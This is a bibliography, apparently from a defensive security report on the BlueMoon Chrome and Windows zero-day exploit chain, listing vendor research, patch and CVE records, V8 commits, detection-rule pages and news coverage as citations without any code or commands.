- [GitHub: AmpedWasTaken/BlueMoon-Windows-Exploit-Chain](https://github.com/AmpedWasTaken/BlueMoon-Windows-Exploit-Chain/tree/main) (g1)

**Full source list**

*Primary research*

- **p1**: Proofpoint Threat Research (Mark Kelly, Greg Lesnewich, Konstantin Klinger, Saher Naumaan, Julia Paluch, David Galazin, Stuart Del Caliz), "Once in a BlueMoon: Multiple State-Aligned Threat Actors Rapidly Adopt Novel Exploit Chain Using Chrome and Windows Zero-Days", 2026-09-09 (page modified 2026-09-23). https://www.proofpoint.com/us/blog/threat-insight/once-bluemoon-multiple-state-aligned-threat-actors-rapidly-adopt-novel-exploit
- **v1**: Volexity (Ankur Saini, Conor Quigley, Sean Koessel, Steven Adair, Tom Lancaster), "Mind the (Patch) Gap: Multiple Chinese Threat Actors Chain 0-Day Exploits in Chrome & Windows", 2026-09-09. https://www.volexity.com/blog/2026/09/09/mind-the-patch-gap-multiple-chinese-threat-actors-chain-0-day-exploits-in-chrome-windows/
- **v2**: Volexity (Damien Cash, Tom Lancaster), "Mind the (Patch) Gap Part 2: Fake Websites Used to Deploy Chrome & Windows 0-Day Exploits", 2026-09-21. https://www.volexity.com/blog/2026/09/21/mind-the-patch-gap-part-2-fake-websites-used-to-deploy-chrome-windows-0-day-exploits/
- **v3**: Volexity Volcano Team, "Mind the (Patch) Gap Part 3: Analysis with Volexity Volcano, Threat Intel and MCP", 2026-10-16. https://www.volexity.com/blog/2026/10/16/mind-the-patch-gap-part-3-analysis-with-volexity-volcano-threat-intel-and-mcp/
- **vt1**: Volexity, threat-intel GitHub repository, folders "2026/2026-09-09 Chrome" and "2026/2026-09-21 Chrome-part-2" (`iocs.csv`, `rules.yar`; file names checked 2026-12-21, contents not reviewed). https://github.com/volexity/threat-intel

*Vendor and official records*

- **c1**: Google Chrome Releases (Srinivas Sista), "Stable Channel Update for Desktop", 2026-09-03. https://chromereleases.googleblog.com/2026/09/stable-channel-update-for-desktop_01882797386.html
- **c2**: Google Chrome Releases (Srinivas Sista), "Stable Channel Update for Desktop", 2026-09-08. https://chromereleases.googleblog.com/2026/09/stable-channel-update-for-desktop_0808145027.html
- **c3**: Google Chrome Enterprise Help, "Manage Chrome updates (Windows)", undated (accessed 2026-12-21). https://support.google.com/chrome/a/answer/6350036
- **c4**: Google Chrome Enterprise Help, "Notify users to restart to apply pending updates", undated (accessed 2026-12-21). https://support.google.com/chrome/a/answer/7679871
- **c5**: V8 project, commit e0562d87, "[compiler] Don't inline Array.prototype.sort on mixed elements kinds" (Fixed: 542403045), 2026-08-07. https://github.com/v8/v8/commit/e0562d87ad9c17042b581582c99237d798572e67 (also https://chromium.googlesource.com/v8/v8.git/+/e0562d87)
- **c6**: V8 project, commit 36079c36, "[wasm][sandbox] Fix side effects of WasmGetOwnProperty builtin" (Fixed: 543557673), 2026-08-11. https://github.com/v8/v8/commit/36079c36283aaf3d0cee0797e46ddc278988f7f2
- **cve1**: CVE Program, CVE-2026-85046 record (published 2026-09-03, updated 2026-09-21). https://www.cve.org/CVERecord?id=CVE-2026-85046
- **cve2**: CVE Program, CVE-2026-87491 record (published 2026-09-09, updated 2026-09-21). https://www.cve.org/CVERecord?id=CVE-2026-87491
- **cve3**: CVE Program, CVE-2026-85880 record (published 2026-09-08, updated 2026-12-15). https://www.cve.org/CVERecord?id=CVE-2026-85880
- **k1**: CISA, Known Exploited Vulnerabilities catalog, catalog version 2026.12.18 (entries added 2026-09-04, 2026-09-08 and 2026-09-09). https://www.cisa.gov/known-exploited-vulnerabilities-catalog ; data file read: https://github.com/cisagov/kev-data/blob/b1ef00331a9d0310564b42d15796615e02b73a28/known_exploited_vulnerabilities.json
- **m1**: Microsoft Security Response Center, Security Update Guide, "CVE-2026-85880: Windows Advanced Local Procedure Call (ALPC) Elevation of Privilege Vulnerability", 2026-09-08 (revised 2026-09-16). https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-85880
- **m2**: Microsoft Security Response Center, Security Update Guide API, affected products and KBs for CVE-2026-85880, 2026-09-08. https://api.msrc.microsoft.com/sug/v2.0/en-US/affectedProduct?$filter=cveNumber%20eq%20'CVE-2026-85880'
- **m3**: Microsoft Security Response Center, Security Update Guide API, Microsoft Edge entries for CVE-2026-85046 and CVE-2026-87491, 2026-09-09 and 2026-09-11. https://api.msrc.microsoft.com/sug/v2.0/en-US/affectedProduct?$filter=cveNumber%20eq%20'CVE-2026-87491'%20or%20cveNumber%20eq%20'CVE-2026-85046'
- **m4**: Microsoft Support, "September 8, 2026—KB5122878 (OS Builds 19045.7725 and 19044.7725)", 2026-09-08. https://support.microsoft.com/help/5122878
- **m5**: Microsoft Learn, "Release notes for Microsoft Edge security updates" (entries of 2026-09-02, 2026-09-04 and 2026-09-10). https://learn.microsoft.com/en-us/deployedge/microsoft-edge-relnotes-security
- **n1**: NIST National Vulnerability Database, CVE detail pages for the three CVEs (not retrievable; nothing in this report is attributed to NVD). https://nvd.nist.gov/vuln/detail/CVE-2026-85046

*Supporting technical references*

- **d1**: V8 team, "The V8 Sandbox", v8.dev blog, undated in notes (accessed 2026-12-21). https://v8.dev/blog/sandbox
- **d2**: V8 project, `src/sandbox/README.md`, accessed 2026-12-21. https://chromium.googlesource.com/v8/v8.git/+/refs/heads/main/src/sandbox/README.md
- **d3**: Chromium project, "Sandbox" design document (`docs/design/sandbox.md`), accessed 2026-12-21. https://chromium.googlesource.com/chromium/src/+/main/docs/design/sandbox.md
- **d4**: Chromium project, "Site Isolation", accessed 2026-12-21. https://www.chromium.org/Home/chromium-security/site-isolation/
- **d5**: Chromium project, "Process Model and Site Isolation" (`docs/process_model_and_site_isolation.md`), accessed 2026-12-21. https://chromium.googlesource.com/chromium/src/+/main/docs/process_model_and_site_isolation.md
- **m6**: Microsoft Learn, "Mandatory Integrity Control", accessed 2026-12-21. https://learn.microsoft.com/en-us/windows/win32/secauthz/mandatory-integrity-control
- **m7**: Microsoft NTDebugging blog (archived), "LPC (Local Procedure Calls) Part 1: Architecture", accessed 2026-12-21. https://learn.microsoft.com/en-us/archive/blogs/ntdebugging/lpc-local-procedure-calls-part-1-architecture
- **m8**: Microsoft Learn, "Enable memory integrity" (virtualization-based protection of code integrity), accessed 2026-12-21. https://learn.microsoft.com/en-us/windows/security/hardware-security/enable-virtualization-based-protection-of-code-integrity
- **m9**: Microsoft Sysinternals, "Sysmon", accessed 2026-12-21. https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon
- **m10**: Microsoft Learn, "4688(S): A new process has been created", accessed 2026-12-21. https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688
- **m11**: Microsoft Learn, "Get-HotFix", accessed 2026-12-21. https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-hotfix
- **m12**: Microsoft Learn, Windows release health, "Windows 10 release information", accessed 2026-12-21. https://learn.microsoft.com/en-us/windows/release-health/release-information
- **a1**: MITRE, ATT&CK Enterprise techniques, accessed 2026-12-21. https://attack.mitre.org/techniques/enterprise/
- **sg1**: SigmaHQ, "Suspicious Curl.EXE Download" (modified 2023-02-21). https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_curl_susp_download.yml
- **sg2**: SigmaHQ, "File Download From IP URL Via Curl.EXE" (2023-10-18). https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_curl_download_direct_ip_exec.yml
- **sg3**: SigmaHQ, "Suspicious SYSTEM User Process Creation" (modified 2026-12-01). https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_system_user_anomaly.yml
- **sg4**: SigmaHQ, "Windows Shell/Scripting Processes Spawning Suspicious Programs". https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_shell_spawn_susp_program.yml
- **sg5**: SigmaHQ repository file manifest via jsDelivr (rule names only), accessed 2026-12-21. https://data.jsdelivr.com/v1/packages/gh/SigmaHQ/sigma@master?structure=flat
- **x1**: Yarden Shafir, Windows Internals blog, "KASLR Leaks Restriction" (expert secondary source), accessed 2026-12-21. https://windows-internals.com/kaslr-leaks-restriction/
- **x2**: FileWave Knowledge Base, "Understanding and utilizing the Windows Update Build Revision (UBR) number", accessed 2026-12-21. https://kb.filewave.com/books/software-updates-windows/page/understanding-and-utilizing-the-windows-update-build-revision-ubr-number
- **x3**: Silent Install HQ, "Create a Custom Detection Script for Google Chrome (PowerShell)", accessed 2026-12-21. https://silentinstallhq.com/create-a-custom-detection-script-for-google-chrome-powershell/
- **x4**: Splunk Security Content, "Windows Chrome Auto-Update Disabled via Registry", accessed 2026-12-21. https://research.splunk.com/endpoint/619eac6c-0f03-4699-ae29-5f337877bcf9/
- **r1**: Soufian El Yadmani, Robin The, Olga Gadyatskaya, "Beyond the Surface: Investigating Malicious CVE Proof of Concept Exploits on GitHub", arXiv:2210.08374. https://arxiv.org/abs/2210.08374

*Secondary sources (news, aggregators and community)*

- **s1**: BleepingComputer (Bill Toulas), "New 'BlueMoon' kit exploited Windows and Chrome zero-day flaws", 2026-09-10. https://www.bleepingcomputer.com/news/security/new-bluemoon-kit-exploited-windows-and-chrome-zero-day-flaws/
- **s2**: SecurityWeek (Ionut Arghire), "BlueMoon Exploit Kit Chains Recent Chrome, Windows Zero-Days", 2026-09-12. https://www.securityweek.com/bluemoon-exploit-kit-chains-recent-chrome-windows-zero-days/
- **s3**: The Hacker News (Ravie Lakshmanan), "Four Spy Groups Used the Same Chrome and Windows Exploit Kit Within a Week", 2026-09-09. https://thehackernews.com/2026/09/four-spy-groups-used-same-chrome-and.html
- **s4**: CSO Online (Taryn Plumb), "Attackers are weaponizing the gap between Chromium fixes and Chrome patches", 2026-09-10. https://www.csoonline.com/article/4220939/attackers-are-weaponizing-the-gap-between-chromium-fixes-and-chrome-patches.html
- **s5**: Malwarebytes Labs (Pieter Arntz), "BlueMoon exploit kit turns Chrome and Windows flaws into attacks", 2026-09-10. https://www.malwarebytes.com/blog/bugs/2026/09/bluemoon-exploit-kit-turns-chrome-and-windows-flaws-into-attacks
- **t1**: Tenable, CVE pages for CVE-2026-85046, CVE-2026-87491 and CVE-2026-85880 (updated 2026-09-21 to 2026-09-24). https://www.tenable.com/cve/CVE-2026-85046 ; https://www.tenable.com/cve/CVE-2026-87491 ; https://www.tenable.com/cve/CVE-2026-85880
- **t2**: Tenable, "Microsoft's September 2026 Patch Tuesday Addresses 964 CVEs (CVE-2026-81963, CVE-2026-85880)", 2026-09-08. https://www.tenable.com/blog/microsofts-september-2026-patch-tuesday-addresses-964-cves-cve-2026-81963-cve-2026-85880
- **q1**: Qualys ThreatPROTECT, "Microsoft Patch Tuesday, September 2026 Security Update Review", 2026-09-09. https://threatprotect.qualys.com/2026/09/09/microsoft-patch-tuesday-september-2026-security-update-review/
- **me1**: ManageEngine, "Patch Tuesday Updates September 2026", 2026-09. https://pitstop.manageengine.com/portal/en/community/topic/patch-tuesday-updates-september-2026
- **g1**: AmpedWasTaken (GitHub), "BlueMoon-Windows-Exploit-Chain" repository (README read as text; creation date not retrieved). https://github.com/AmpedWasTaken/BlueMoon-Windows-Exploit-Chain/tree/main (README: https://raw.githubusercontent.com/AmpedWasTaken/BlueMoon-Windows-Exploit-Chain/main/README.md)
- **g2**: jsDelivr, file manifest for the g1 repository (file names and sizes only), accessed 2026-12-21. https://data.jsdelivr.com/v1/packages/gh/AmpedWasTaken/BlueMoon-Windows-Exploit-Chain@main?structure=flat